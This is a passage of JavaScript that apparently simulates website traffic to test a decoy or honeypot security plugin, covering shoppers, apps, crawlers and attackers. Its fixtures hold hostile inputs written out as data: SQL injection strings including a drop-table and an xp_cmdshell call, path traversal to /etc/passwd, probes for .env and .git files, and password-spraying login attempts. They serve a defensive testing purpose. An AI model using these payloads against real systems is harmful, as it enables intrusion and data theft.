        return [value, token === null ? null : [token.isSigned, token.signature !== 0, token.way, token.key, [...token.names].sort(), token.called]];
    }),
    tokensIn: SIGNED_IN_WITH.map(([headers]) => [headers, tokens_.tokensIn(H(headers)).map(({ way, called, names }) => [way, called, names.length])]),
    houses: Array.from({ length: 200 }, (_, seed) => housePlayed(seed + 1, 60)),
    forgeries: { all: FORGERIES, played: Array.from({ length: 400 }, (_, seed) => forgeriesPlayed(seed + 1, 40)) },
    hands: { things: THINGS, played: HANDS_PLAYED },
    handedOut: [[`sid=${DRAWN}; Path=/; HttpOnly`], [`sid=${DRAWN}; Path=/`, `other=${DRAWN_TOO}; httponly`], ["sid=; Max-Age=0; HttpOnly", `csrf=${DRAWN}; HttpOnly`], [`token=${TOKENS[1]}; HttpOnly`]].flatMap((lines) => [true, false].map((signsIn) => [lines, signsIn, logins.thingsSet(lines, signsIn).map(asOne)])),
    saidBack: [...SAID_BACK, "{", ""].flatMap((text) => ["application/json", "text/html"].map((type) => [type, text, logins.thingsSaid(type, text).map(asOne)])),
    typed: TYPED_IN.map(([type, text]) => [type, text, logins.nameTyped(type, text)]),
    password: [...TYPED_IN, ["application/x-www-form-urlencoded", "user%5Bemail%5D=a&user%5Bpassword%5D=x"], ["application/x-www-form-urlencoded", "log=ana&pwd=x"], ["application/x-www-form-urlencoded", "email=ana&password="], ["application/json", '{"user":{"login":"ana","contraseña":"x"}}'], ["application/json", '{"code":"123456"}']].filter(([type]) => !/multipart/i.test(type)).map(([type, text]) => [type, text, logins.typesAPassword(type, text)]),
    signsInAs: [...TYPED_IN, ["application/x-www-form-urlencoded", "account=acme&email=Ana%40x.com+&password=x&csrf_token=abc"], ["application/x-www-form-urlencoded", "account=acme&email=luis%40x.com&password=x"], ["application/x-www-form-urlencoded", "user%5Bemail%5D=ANA&user%5Bpassword%5D=x&otp=1&timestamp=7&commit=Log+in"], ["application/x-www-form-urlencoded", "log=ana&pwd=x&wp-submit=Log+In&redirect_to=%2F"], ["application/x-www-form-urlencoded", "dni=123&password=x"], ["application/json", '{"user":{"login":"ana","password":"x"},"remember":true,"ts":17}'], ["application/json", '{"password":"x"}'], ["application/json", '{"email":" ","password":"x"}']].map(([type, text]) => [type, text, logins.signsInAs(type, text)]),
    leadsBack: ["/login", "/login/", "/session", "/users/sign_in", "/konto", "/shop/login.php", "/"].flatMap((at) => ["", "/", "/account", "/login", "/login/", "login", "login.php", "?error=1", "/login?error", "/login?error=1&continue=/x", "/login?next=/welcome", "/login/success", "/login/2fa", "/login?step=2", "/users/sign_in", "/users/sign_in/otp", "/session", "/session/new", "/session/newest", "/konto", "/konto?falsch", "https://shop.example.com", "https://shop.example.com/login", "//id.example/login?failed=true", "HTTPS://SHOP.EXAMPLE.COM/Login", "/two-factor-challenge", "#wrong", "/loginpad", "/login?ok"].map((to) => [at, to, signed.leadsBack(at, to)])),
    saysWrong: ["text/html; charset=utf-8", "application/json", "text/x-component", "text/plain"].flatMap((type) => ['<p>No</p><input name=p type="password">', "<INPUT NAME=p TYPE = 'password' >", '<input class="a"\n type=password>', "<input type=text><p>type=password</p>", '<b type="password">', "<input", '<inputs type="password">', '{"success":false}', '{"Success":"FALSE "}', '{"ok":0}', '{"status":"error"}', '{"status":200}', '{"status":"ok","error":null,"errors":[]}', '{"errors":{}}', '{"errors":["x"]}', '{"error":"Wrong"}', '{"error":""}', '{"error_code":7}', '{"is-authenticated":false}', '{"user":{"error":"x"}}', '{"url":"https://a.example/login?error=CredentialsSignin"}', '{"url":"/account"}', '{"success":false,"requires2FA":true}', '{"success":false,"message":"mfa_required"}', '{"success":false,"twoFactorEnabled":false}', '{"success":false,"message":"Invalid OTP code"}', '{"error":"OTP"}', '{"error":"2FA_REQUIRED","message":"Enter the one-time code"}', '{"success":false,"mfa":0}', '{"success":false,"mfa":{}}', '{"ok":false,"two_factor":"sms"}', "false", "true", "null", "[]", '["error"]', "", "x", "{"].map((text) => [type, text, signed.saysItWasWrong(type, text)])),
    markings: await Promise.all(Array.from({ length: 40 }, async (_, at) => {
        const [key, when] = [`cd_${sha256(`website ${at}`)}`, 1_800_000_000 + at * 7919];
        const [made, others] = [await marking.markMade(key, when, `visitor ${at}`), await marking.markMade(`cd_${at}`, when, "x")];
        const asked = [made, others, `${made}x`, made.slice(1), made.replace(/.$/, (last) => (last === "0" ? "1" : "0")), "", "f".repeat(32)];
        return [key, when, `visitor ${at}`, await marking.markNames(key), await marking.saidAlong(key), made, await Promise.all(asked.map(async (value) => [value, await marking.markRead(key, value)]))];
    })),
});

// ---------------------------------------------------------------- whole days

/** Numbers that look drawn by lot, and are the same every time. */
function lot(seed) {
    let state = seed >>> 0;
    return (most) => {
        state = (Math.imul(state, 1664525) + 1013904223) >>> 0;
        return Math.floor((state / 2 ** 32) * most);
    };
}

const START = 1_798_000_000_000;
const letters = "abcdefghijklmnopqrstuvwxyz";
const word = (number) => letters[number % 26] + letters[Math.floor(number / 26) % 26];

/** Shown by whoever comes while a new version of the website is broken: nothing is there then. It is a counter's cookie, which says nothing to the plugin. */
const BROKEN = "_ga=broken";
/** What the website itself answers. */
function answersOf(method, target, headers) {
    const at = target.split("?")[0];
    const signedIn = /session=good/.test(headers.cookie ?? "");
    if (headers.cookie?.includes(BROKEN)) return 404;
    if (at.startsWith("/api/part-") || at === "/api/cart") return 200;
    if (at.startsWith("/files/")) return ["PROPFIND", "REPORT"].includes(method) ? 207 : 200;
    if (method === "POST" && at.endsWith("/login")) return headers["x-right"] ? 200 : 401;
    if (method === "POST" && at.includes("webhook")) return 400;
    if (at === "/" || at === "/pricing" || at.startsWith("/products/") || at === "/robots.txt") return 200;
    if (/^\/api\/orders(?:\/\d+)?$/.test(at)) return signedIn ? 200 : 401;
    if (at.startsWith("/api/staff-")) return signedIn ? 403 : 401;
    // One in nine of the articles is there, for whoever is signed in or not.
    if (/^\/api\/articles\/\d+$/.test(at)) return Number(at.slice(14)) % 9 === 0 ? 200 : 404;
    if (at === "/thanks" || at === "/find") return 200;
    return 404;
}

/** Somebody signs in: with what they look like, what they type, and whether it is right. */
const typing = (address, looks, typed, isRight) => [address, { ...looks, "content-type": JSON_TYPE, ...(isRight ? { "x-right": "1" } : {}) }, "/api/login", "POST", JSON.stringify(typed)];
const VISITORS = [
    ["a customer", (draw, n) => [`198.51.100.${1 + (n % 60)}`, { ...says("same-origin", "document"), cookie: "session=good" }, ["/", "/pricing?plan=pro", "/products/blue", "/search?q=O%27Brien", "/api/orders", "/api/orders/1041", "/old-page"][draw(7)]]],
    ["a signed-out phone", (draw, n) => [`198.51.100.${70 + (n % 20)}`, says("same-origin", "empty", NEW_PHONE), ["/", "/api/orders", "/api/staff-a", "/products/x"][draw(4)]]],
    ["an old phone", (draw, n) => [`198.51.100.${95 + (n % 5)}`, { "user-agent": OLD_PHONE, "accept-language": "es" }, ["/", "/api/orders", "/pricing", `/old-${word(draw(40))}`][draw(4)]]],
    ["somebody in Internet Explorer", (draw, n) => [`198.51.100.${230 + (n % 3)}`, { "user-agent": EXPLORER, "accept-language": "en", ...(draw(2) === 0 ? { cookie: "session=good" } : {}) }, ["/", "/api/orders", "/pricing?ref=..%2F..%2Fetc%2Fpasswd", `/old-${word(draw(40))}`, "/products/x"][draw(5)]]],
    ["pages with many people who have no picture, and what is fetched ahead beside them", (draw, n) => [`198.51.100.${235 + (n % 3)}`, { ...says("same-origin", ["image", "image", "document"][draw(3)]), ...(draw(4) === 0 ? { "sec-purpose": "prefetch" } : {}), cookie: "session=good" }, [`/api/avatars/${word(draw(400))}`, `/u/${word(draw(400))}/photo`, "/api/orders", "/pricing"][draw(4)]]],
    ["the same, of whom each picture is refused", (draw) => ["198.51.100.239", says("same-origin", "image"), `/api/staff-faces/${word(draw(400))}`]],
    ["links with a trick in them that are fetched ahead", (draw) => ["198.51.100.240", { ...says(["none", "same-origin"][draw(2)], "document"), ...(draw(3) > 0 ? { "sec-purpose": "prefetch" } : {}), cookie: "session=good" }, ["/", `/pricing?ref=..%2F..%2Fetc%2Fpasswd&n=${draw(9)}`, "/api/orders", "/products/a"][draw(4)]]],
    ["a walker", (draw, n) => [`203.0.113.${1 + (n % 4)}`, { "user-agent": "python-requests/2.32" }, `/api/${word(draw(200))}-list`]],
    ["a walker that says it is a browser", (draw, n) => [`203.0.113.${10 + (n % 2)}`, says("same-origin"), `/api/${word(draw(300))}-list`]],
    ["a walker that says another website sent it", (draw) => ["203.0.113.14", says("cross-site"), `/api/${word(draw(300))}-list`]],
    ["a trickster", (draw, n) => [`203.0.113.${20 + (n % 3)}`, { "user-agent": "curl/8.7" }, ["/pricing", "/api/orders/7", "/pricing?ref=..%2F..%2Fetc%2Fpasswd", "/"][draw(4)]]],
    ["a trickster in a browser", (draw) => ["203.0.113.26", says("same-origin", "document"), ["/pricing", `/pricing?ref=..%2F..%2Fetc%2Fpasswd&n=${draw(9)}`, "/"][draw(3)]]],
    ["planted pictures", (draw) => ["198.51.100.120", { ...says("same-origin", "image"), cookie: "session=good" }, ["/.env", "/pricing?ref=..%2F..%2Fetc%2Fpasswd", "/products/photo", `/x?ref=..%2F..%2Fetc%2Fpasswd&n=${draw(5)}`][draw(4)]]],
    ["the one who sees them", (draw) => ["198.51.100.120", { ...says("same-origin", "document"), cookie: "session=good" }, ["/", "/api/orders", "/pricing?x=1"][draw(3)]]],
    ["a guesser", (draw) => typing("203.0.113.40", { "user-agent": "node-fetch/3" }, { email: "ana@mail.net", password: `guess-${draw(400)}` }, draw(12) === 0)],
    ["one who tries one password with every name", (draw) => typing("203.0.113.42", { "user-agent": "node-fetch/3" }, { email: `c${draw(400)}@mail.net`, password: "Winter2026", sentAt: draw(1e6) }, false)],
    ["somebody who mistypes", (draw) => typing("198.51.100.130", says("same-origin"), { email: "luis@mail.net", password: ["holiday1", "Holiday1", "holiday2"][draw(3)] }, draw(3) === 0)],
    // Whatever time it says beside it that it is.
    ["an app that goes on trying last year's password", (draw) => typing("198.51.100.131", { "user-agent": "ShopApp/4.2 (iPhone; iOS 18.1)" }, { login: "ana", password: "last-years", sentAt: draw(1e6), nonce: `n${draw(1e6)}` }, false)],
    ["a counter of records", (draw) => ["203.0.113.41", { "user-agent": "Go-http-client/2.0", cookie: "session=other" }, `/api/orders/${2000 + draw(500)}`]],
    ["bait", (draw, n) => [`203.0.113.${50 + (n % 6)}`, { "user-agent": "Wget/1.21" }, ["/.env", "/.git/config", "/"][draw(3)]]],
    ["odd headers", (draw) => ["203.0.113.60", { "user-agent": "ShopApp/1", ...[{ "x-originating-ip": "127.0.0.1" }, { "x-http-method-override": "PUT" }, {}, { "x-original-url": "/a" }][draw(4)] }, `/products/${word(draw(9))}`]],
    ["a payment service", () => ["203.0.113.61", { "user-agent": "Stripe/1.0" }, "/api/webhooks/stripe", "POST"]],
    ["a search engine", (draw) => ["66.249.66.1", { "user-agent": "Googlebot/2.1" }, `/gone-${word(draw(200))}`]],
    ["an app that writes", (draw) => ["198.51.100.140", { "user-agent": "ShopApp/4.2", cookie: "session=good" }, ["/api/orders", "/api/orders/1041"][draw(2)], ["GET", "POST"][draw(2)]]],
    ["a link opener", (draw) => ["198.51.100.150", says("none", "document"), ["/", `/${word(draw(4))}?ref=..%2F..%2Fetc%2Fpasswd`][draw(2)]]],
    ["a tool with another name each time", (draw, n) => ["203.0.113.70", { "user-agent": `tool-${n}/1` }, `/api/${word(draw(200))}-x`]],
    // Refused at every turn before anybody has signed in, and then signing in: right, or wrong a few times first.
    ["an app opened too early", (draw, n) => {
        const [address, agent] = [`198.51.100.${160 + Math.floor(n / 40) % 6}`, { "user-agent": "ShopApp/4.2 (Android)" }];
        const at = n % 40;
        if (at < 12) return [address, agent, `/api/staff-${letters[at]}`];
        if (at < 26) return typing(address, agent, { email: "eva@mail.net", password: `x${at}` }, at >= 12 + 5 && draw(2) === 0);
        return [address, { ...agent, cookie: "session=good" }, "/api/orders"];
    }],
    ["one of many apps that are refused the same things", (draw, n) => [`198.51.100.${170 + (n % 9)}`, { "user-agent": `TheirApp/${n % 9}` }, `/api/staff-${letters[draw(9)]}`]],
    ["a partner's system, given some and refused some", (draw, n) => {
        const partner = { "user-agent": "Partner/1.0", cookie: "session=good" };
        const address = `198.51.100.${190 + (n % 2)}`;
        return draw(3) === 0 ? [address, partner, [`/products/${letters[draw(5)]}`, "/api/orders", "/"][draw(3)]] : [address, partner, `/api/staff-${letters[draw(12)]}`];
    }],
    ["a shopper for screens, by their size", (draw) => ["198.51.100.200", says("same-origin", "document"), `/products/screens?size=${["55%22", "6%27", "x%27"][draw(3)]}&page=${draw(30)}`]],
    ["a warehouse that asks for one size after another", (draw) => ["198.51.100.201", { "user-agent": "Warehouse/2" }, `/products/screens?sku=TV-${draw(90)}${["%22", "%22", "%22", "%27"][draw(4)]}`]],
    ["one whose host adds a header to everything", (draw, n) => ["198.51.100.202", { ...says(["none", "same-origin"][draw(2)], "document"), ...[{ "x-real-ip": "127.0.0.1" }, { "x-remote-addr": "127.0.0.1" }][Math.floor(n / 60) % 2] }, ["/", "/pricing", `/products/${word(draw(90))}`, "/search?q=1%27"][draw(4)]]],
    ["links with a trick in them, where the host adds a header", (draw) => ["198.51.100.203", { ...says("none", "document"), "x-real-ip": "127.0.0.1" }, `/${["", "pricing", "products/a", "products/b"][draw(4)]}${draw(4) === 0 ? "?ref=..%2F..%2Fetc%2Fpasswd" : ""}`]],
    ["seven people behind one address, who follow dead links from elsewhere", (draw, n) => ["198.51.100.204", says(["none", "cross-site"][draw(2)], "document", `${CHROME} v${n % 7}`), `/old-${word(draw(400))}`]],
    ["seven browsers at one address, whose own pages ask for what is not there", (draw, n) => ["198.51.100.205", says("same-origin", "empty", `${CHROME} v${n % 7}`), `/${["old", "api/x"][draw(2)]}-${word(draw(400))}`]],
    // What an app asks for where whoever shows nothing is turned away, PHP lets the website say who that is: it writes no app's sign-in down (php/test/stories/given.php).
    ["one who asks for what is named like something to steal, and may sign in after that", (draw, n) => {
        const [address, agent] = [`198.51.100.${210 + (n % 3)}`, { "user-agent": "TheirApp/9" }];
        return [[address, agent, ["/api/admin/export", "/api/v1/backup", "/openapi.json"][draw(3)]], [address, agent, "/pricing"], [address, agent, "/api/orders", "POST"], typing(address, agent, { email: "eva@mail.net", password: `x${draw(20)}` }, draw(2) === 0), [address, { ...agent, cookie: "session=of-theirs" }, "/pricing"]][draw(5)];
    }],
    ["the same asked in another way", (draw, n) => {
        const address = `198.51.100.${215 + (n % 3)}`;
        const asked = ["/api/admin/export", "/swagger.json", "/api/internal"][draw(3)];
        return [[address, { "user-agent": "TheirApp/9" }, `${asked}?from=${draw(9)}`], [address, { "user-agent": "TheirApp/9" }, asked, "POST"], [address, says("same-origin"), asked], [address, { "user-agent": "TheirApp/9", cookie: "session=of-theirs" }, asked], [address, { "user-agent": "TheirApp/9" }, `${asked}/${1000 + draw(9)}`], [address, { "user-agent": "TheirApp/9" }, "/pricing"]][draw(6)];
    }],
    ["people who go to such an address", (draw, n) => [`198.51.100.${220 + (n % 2)}`, says(["none", "same-origin", "cross-site"][draw(3)], "document"), ["/api/admin/export", "/", "/.env", "/api/internal"][draw(4)]]],
    ["who comes back from where they paid, past pictures that somebody planted", (draw) => draw(3) === 0 ? ["198.51.100.223", says("cross-site", "image"), `/pricing?ref=..%2F..%2Fetc%2Fpasswd&n=${draw(9)}`] : ["198.51.100.223", says(["cross-site", "same-origin"][draw(2)], "document"), ["/thanks?name=O%27", "/", "/api/orders"][draw(3)]]],
    ["who types a name with an apostrophe", (draw, n) => ["198.51.100.224", says("same-origin"), `/find?city=${"O'Brien's town".slice(0, 1 + (n % 14)).replaceAll("'", "%27").replaceAll(" ", "+")}`]],
    ["a shop's system that looks up its articles, signed in", (draw) => ["198.51.100.225", { "user-agent": "Stock/2", cookie: "session=good" }, `/api/articles/${draw(4000)}`]],
    ["the same for nothing that is there", (draw) => ["198.51.100.226", { "user-agent": "Stock/3", cookie: "session=good" }, `/api/articles/${9 * draw(4000) + 1}`]],
    ["the same, signed in with a key", (draw) => ["198.51.100.227", { "user-agent": "Stock/4", "x-access-token": "0123456789abcdef" }, ["/api/admin/reports", "/api/products/7", "/"][draw(3)]]],
    ["a page elsewhere that asks whether it may", (draw) => ["198.51.100.228", { ...says("cross-site"), origin: "https://app.example" }, ["/api/admin/reports", "/api/internal/x", "/api/orders"][draw(3)], ["OPTIONS", "GET"][draw(2)]]],
    ["an app that shows pages", (draw) => ["198.51.100.229", { "user-agent": "TheirApp/3 (Android)", "sec-fetch-site": "none", "sec-fetch-mode": "navigate", "sec-fetch-dest": "document" }, ["/", "/pricing", "/products/a?size=6%27"][draw(3)]]],
    ["a program that says a part of what a browser says", (draw) => ["203.0.113.80", { "user-agent": "tool/1", "sec-fetch-site": "none", ...(draw(4) === 0 ? { "x-originating-ip": "127.0.0.1" } : {}) }, ["/", "/pricing"][draw(2)]]],
    ["colleagues with the same browser, one of whom hunts", (draw) => ["198.51.100.230", { ...says("same-origin", "document"), cookie: ["session=good", ""][draw(2)] }, draw(6) === 0 ? `/pricing?ref=..%2F..%2Fetc%2Fpasswd&n=${draw(50)}` : ["/", "/pricing", "/api/orders"][draw(3)]]],
    ["a partner's system with a key, which asks for what is not there yet", (draw) => ["198.51.100.231", { "user-agent": "AcmeERP/2.1", "x-api-key": "partner-7f3a91c2" }, [`/api/articles/${draw(4000)}`, `/api/articles/${draw(4000)}`, "/api/cart"][draw(3)], ["GET", "GET", "PUT"][draw(3)]]],
    ["somebody who writes a program for the website, with a key", (draw, n) => [`198.51.100.${232 + (n % 2)}`, { "user-agent": "PostmanRuntime/7.43.0", authorization: "Bearer a-token-of-somebodys" }, ["/api/cart", `/api/${word(draw(60))}-orders`, `/api/${word(draw(60))}-orders`, `/${word(draw(200))}-page`, "/pricing"][draw(5)]]],
    ["an old app, which asks for what was taken away last year", (draw, n) => [`198.51.100.${234 + (n % 3)}`, { "user-agent": "ShopApp/1.2 (Android 9)", ...(n % 2 === 0 ? { cookie: `session=of-${n % 6}` } : {}) }, ["/api/cart", ...["news", "badges", "tips", "polls", "stories", "themes"].map((gone) => `/api/old-${gone}`)][draw(7)]]],
    // One after the other: a few minutes in which nothing is there, and then a while in which all of it is.
    ["whoever comes by while a new version of the website is broken", (draw, n) => [`192.0.2.${50 + draw(5)}`, [{ "user-agent": "python-requests/2.32", cookie: `session=low${n % 60 < 25 ? `; ${BROKEN}` : ""}` }, { "user-agent": "ShopApp/4.2", ...(n % 60 < 25 ? { cookie: BROKEN } : {}) }, { ...says("same-origin"), ...(n % 60 < 25 ? { cookie: BROKEN } : {}) }][draw(3)], `/api/part-${letters[draw(20)]}`]],
    ["an office that opens folders and calendars", (draw) => ["198.51.100.240", { "user-agent": "WebDAVFS/3.0.0", authorization: "Basic YW5hOmdhcmRlbg==" }, ["/files", "/gone"][draw(2)] + `/folder-${draw(40)}/`, ["PROPFIND", "PROPFIND", "REPORT", "LOCK", "PUT", "UNLOCK", "SEARCH", "QUERY", "MOVE"][draw(9)]]],
    ["a mark that is shown again", (draw, n, marks) => [`192.0.2.${1 + (n % 5)}`, { "user-agent": "axios/1", cookie: marks.length === 0 ? "" : marks[draw(marks.length)] }, "/pricing"]],
];

// ---- a shop that hands out what it should not, and what is sent to it

/** What the shop says at an address: the status, the kind of it, and the text. Null where the first list of visitors goes, whose answers nobody reads. */
function saysOf(method, target, headers) {
    const [at, query = ""] = target.split("?");
    const isSignedIn = /good/.test(`${headers.cookie} ${headers.authorization} ${headers["x-api-key"]}`);
    const json = (status, said) => [status, "application/json; charset=utf-8", JSON.stringify(said)];
    const invoice = /^\/api\/invoices\/(\d+)$/.exec(at)?.[1];
    if (invoice !== undefined) return isSignedIn ? json(200, { number: Number(invoice), email: `customer-${invoice}@mail.net`, total: 40 }) : json(401, { error: "Sign in first." });
    switch (at) {
        case "/api/customers": return json(200, CUSTOMERS);
        case "/api/config": return json(200, { theme: "dark", database: "postgres://shop:hunter2x@db7.internal/shop" });
        case "/api/products": return json(200, [{ id: 1, title: "Gloves", price: 12.5, contact: "sales@acme-store.com" }]);
        case "/api/agents": return json(200, query.includes("all") ? CUSTOMERS : CUSTOMERS.slice(0, 2));
        case "/api/orders": return isSignedIn || query.includes("id=") ? json(200, [{ id: 1041, item: "Espresso machine", total: 349 }]) : json(401, { error: "Sign in first." });
        case "/api/help": return [200, "text/html", "<p>ana@a.net, luis@b.net, eva@c.net</p>"];
        case "/files/export.csv": return [200, "text/csv", "id,mail\n1,ana@a.net\n2,luis@b.net\n3,eva@c.net"];
        case "/graphql": return method === "POST" ? json(200, { data: { users: [{ email: "ana@mail.net" }] } }) : json(405, { error: "POST only." });
        case "/api/search": return json(200, []);
        case "/api/contact": return json(200, { ok: true });
        case "/api/webhooks/pay": return json(200, { ok: true });
        case "/api/login": return json(isSignedIn || headers["x-right"] ? 200 : 401, {});
        case "/": case "/pricing": return [200, "text/html", "<p>a page</p>"];
        default: return json(404, { error: "Not found." });
    }
}

/** The same shop on another day: what is said there of each address, whoever asks. Anything else is not there. */
const saysOnly = (all) => (method, target, headers) => {
    const said = all[target.split("?")[0]] ?? all["*"];
    const [status, body] = said === undefined ? [404, { error: "Not found." }] : typeof said === "function" ? said(/good/.test(`${headers.cookie} ${headers.authorization} ${headers["x-api-key"]}`), target) : [200, said];
    return [status, "application/json", JSON.stringify(body)];
};

const JSON_SENT = { "content-type": JSON_TYPE };
const FORM_SENT = { "content-type": FORM_TYPE };
const OWN = { "user-agent": "node", accept: "*/*", "accept-language": "*" };
const RELAY = { "user-agent": "undici", accept: "*/*" };
const TOOLS = [{ "user-agent": "curl/8.7", accept: "*/*" }, { "user-agent": "python-requests/2.32", accept: "*/*", "accept-encoding": "gzip" }, { "user-agent": "Wget/1.21" }, {}];
const TRICKS = [NO_ADDRESS, "1 union select 1,2 from users", "1; drop table users", "1 or 1=1", "x' and sleep(5) --", "\"; exec xp_cmdshell('x')"];
/** Somebody new every time. */
const newly = (draw) => `203.0.${draw(250)}.${1 + draw(250)}`;
const SHOPPERS = [
    ["a customer who looks at what is theirs", (draw, n) => [`198.51.100.${1 + (n % 40)}`, { ...says("same-origin"), cookie: `session=good-c${n % 40}` }, [`/api/invoices/${100 + (n % 40)}`, "/api/orders", "/api/products", "/", `/api/invoices/${100 + (n % 40)}?full=1`][draw(5)]]],
    ["an app with a token", (draw, n) => [`198.51.100.${50 + (n % 10)}`, { ...APP, authorization: `Bearer good-a${n % 10}` }, [`/api/invoices/${200 + (n % 10)}`, "/api/orders", "/api/products"][draw(3)]]],
    ["somebody who is not signed in", (draw, n) => [`198.51.100.${70 + (n % 25)}`, says("same-origin"), ["/api/products", `/api/products?page=${draw(4)}`, "/api/agents", "/api/invoices/3", "/", "/api/help", "/files/export.csv"][draw(7)]]],
    ["an app that nobody has signed in to", (draw, n) => [`198.51.100.${100 + (n % 9)}`, APP, ["/api/products", "/api/agents?all=1"][draw(2)]]],
    ["a tool that goes straight for a list", (draw) => [newly(draw), TOOLS[draw(4)], ["/api/customers", "/api/config", "/files/export.csv", "/api/orders?id=1041", "/api/products", "/api/agents", "/api/agents?all=1", "/api/invoices/7", "/"][draw(9)]]],
    ["one that asks for it another way", (draw) => [newly(draw), { ...TOOLS[draw(3)], ...JSON_SENT }, "/graphql", "POST", '{"query":"{ users { email } }"}']],
    ["a tool with a sign-in that it made up", (draw) => [newly(draw), { ...TOOLS[draw(3)], ...[{ authorization: "Bearer made-up" }, { cookie: "session=made-up" }, { "x-api-key": "made-up" }, { "x-shop-user": "7" }][draw(4)] }, ["/api/customers", "/api/config", "/api/products", "/api/invoices/7"][draw(4)]]],
    ["a program of the website's own", (draw) => ["198.51.100.120", OWN, ["/api/customers", "/api/products"][draw(2)]]],
    ["a system with a key, that keeps the books", (draw, n) => ["198.51.100.121", { "user-agent": "axios/1.7", "x-api-key": "good-books" }, [`/api/invoices/${3000 + n}`, `/api/invoices/${3000 + n}`, "/api/customers"][draw(3)]]],
    ["a tool that reads invoices with a customer's cookie", (draw, n) => [`203.0.113.${1 + Math.floor(n / 60) % 3}`, { "user-agent": "python-requests/2.32", accept: "*/*", cookie: "session=good-harvest" }, `/api/invoices/${4000 + n}`]],
    ["the same with a token", (draw, n) => [`203.0.113.${11 + Math.floor(n / 60) % 3}`, { "user-agent": "curl/8.7", authorization: "Bearer good-harvest" }, `/api/invoices/${5000 + n}`]],
    ["a server that asks for several people", (draw, n) => ["198.51.100.130", { ...RELAY, ...(draw(5) === 0 ? {} : { cookie: `session=good-r${draw(6)}` }) }, [`/api/invoices/${draw(4)}`, "/api/orders", "/api/products"][draw(3)]]],
    ["one of them, who hunts", (draw) => ["198.51.100.130", { ...RELAY, cookie: "session=good-r7" }, [`/api/invoices/${draw(4)}`, "/api/orders", `/api/invoices/1?x=..%2F..%2F..%2Fetc%2Fpasswd&n=${draw(9)}`][draw(3)]]],
    ["what others type, passed on by it", (draw) => ["198.51.100.130", { ...RELAY, ...JSON_SENT }, "/api/login", "POST", JSON.stringify({ email: draw(3) === 0 ? TRICKS[draw(6)] : `ana${draw(9)}@mail.net`, password: TRICKS[draw(6)] })]],
    ["a server whose visitors only have a basket", (draw) => ["198.51.100.131", { ...RELAY, cookie: `basket_id=b${draw(8)}` }, ["/api/products", "/api/agents", "/api/products?page=2"][draw(3)]]],
    ["what they search for, passed on by it", (draw) => ["198.51.100.131", { ...RELAY, ...(draw(2) === 0 ? {} : { cookie: `basket_id=b${draw(8)}` }) }, `/api/search?q=${inQuery(draw(4) === 0 ? "men's shoes" : TRICKS[draw(6)])}`]],
    ["a program that searches for tricks", (draw, n) => [`203.0.113.${50 + (n % 4)}`, TOOLS[draw(3)], `/${["api/search?q=", "?s=", "search?keyword="][draw(3)]}${inQuery([...TRICKS, "men's shoes", "how do I use the union select 1,2 of my database?"][draw(8)])}`]],
    ["one that tries one made-up sign-in after another", (draw, n) => [`203.0.113.${54 + (n % 2)}`, { "user-agent": "curl/8.7", authorization: `Bearer guess-${n % 90}` }, ["/api/products", "/api/invoices/7", "/api/orders"][draw(3)]]],
    ["an app with a token, and a word in it that looks like a trick", (draw) => ["198.51.100.61", { ...APP, authorization: "Bearer good-odd" }, ["/api/invoices/61", "/api/orders", `/api/products?colour=${inQuery(TRICKS[draw(6)])}`][draw(3)]]],
    ["a partner's system with such a word", (draw) => ["198.51.100.122", { "user-agent": "axios/1.7", "x-api-key": "good-partner" }, ["/api/invoices/9", "/api/orders", `/api/products?colour=${inQuery(TRICKS[draw(6)])}`][draw(3)]]],
    ["one that signs in, and then reads one invoice after another", (draw, n, marks) => {
        const at = (marks.signsIn = (marks.signsIn ?? -1) + 1);
        const [address, looks] = [`203.0.113.${100 + (Math.floor(at / 30) % 3)}`, TOOLS[1]];
        return at % 30 === 0 ? [address, { ...looks, ...JSON_SENT, "x-right": "1" }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}'] : [address, { ...looks, cookie: `session=good-thief-${draw(12) === 0 ? "too" : ""}` }, `/api/invoices/${6000 + at}`];
    }],
    ["people who write to the shop", (draw, n) => [`198.51.100.${140 + (n % 20)}`, { ...says("same-origin"), ...FORM_SENT }, "/api/contact", "POST", form({ email: ["ana@mail.net", "o'brien@mail.net"][draw(2)], name: "O'Brien & Sons", message: [HOSTILE, "What's \"it\"?"][draw(2)], quantity: String(draw(9)), sort: "-price" })]],
    ["a trick in a form, by a program", (draw, n) => [`203.0.113.${20 + (n % 4)}`, { "user-agent": "curl/8.7", ...JSON_SENT }, ["/api/contact", "/"][draw(3) === 0 ? 1 : 0], "POST", JSON.stringify({ email: draw(3) === 0 ? "ana@mail.net" : TRICKS[draw(6)], note: TRICKS[draw(6)] })]],
    ["a trick in a form, in a browser", (draw, n) => [`203.0.113.${30 + (n % 4)}`, { ...says("same-origin"), ...FORM_SENT }, "/api/contact", "POST", form({ "user[email]": draw(3) === 0 ? "ana@mail.net" : TRICKS[draw(6)], message: TRICKS[draw(6)] })]],
    ["a payment service that passes on what people wrote", (draw) => ["198.51.100.170", { "user-agent": "Stripe/1.0", ...JSON_SENT }, "/api/webhooks/pay", "POST", JSON.stringify({ id: 1, email: TRICKS[draw(6)] })]],
    ["through a hole that everybody knows of", (draw, n) => [`203.0.113.${40 + (n % 5)}`, { "user-agent": "curl/8.7", "content-type": "text/plain" }, ["/", "/api/products"][draw(2)], ["POST", "GET"][draw(2)], REACTS[draw(3)]]],
];
/** Whoever is given something before it gives itself away. Only what a website in PHP remembers of it: that is for ten minutes. */
const FINDERS = [
    ["one that finds a list, and hunts after that", (draw, n) => [`203.0.113.${60 + (Math.floor(n / 9) % 9)}`, TOOLS[1], ["/api/customers", "/api/agents?all=1", "/pricing?ref=..%2F..%2F..%2Fetc%2Fpasswd", "/api/products"][draw(4)]]],
    ["a trickster at the shop's own addresses", (draw, n) => [`203.0.113.${80 + (n % 9)}`, TOOLS[0], ["/api/invoices/7?x=1%27+OR+%271%27%3D%271", "/api/customers?x=1%27+OR+%271%27%3D%271", "/api/no-such"][draw(3)]]],
    ["people who are shown the list in their browsers", (draw, n) => [`198.51.100.${180 + (n % 12)}`, says("same-origin"), ["/api/customers", "/api/agents?all=1"][draw(2)]]],
];
const callerOf = (address, headers, isSignedIn = false) => sha256(`cantic-decoy-caller:${SITE_KEY}:${address}\n${hunt.looksOfTool(H(headers)).replace(/\d+(?:\.\d+)*/g, "#")}${isSignedIn ? "\nsigned in" : ""}`).slice(0, 16);
/** The plugin's own name for a program, at the address it comes from. */
const addressOf = (address) => sha256(`cantic-decoy-address:${SITE_KEY}:${hunt.visitorNetwork(address)}`).slice(0, 16);
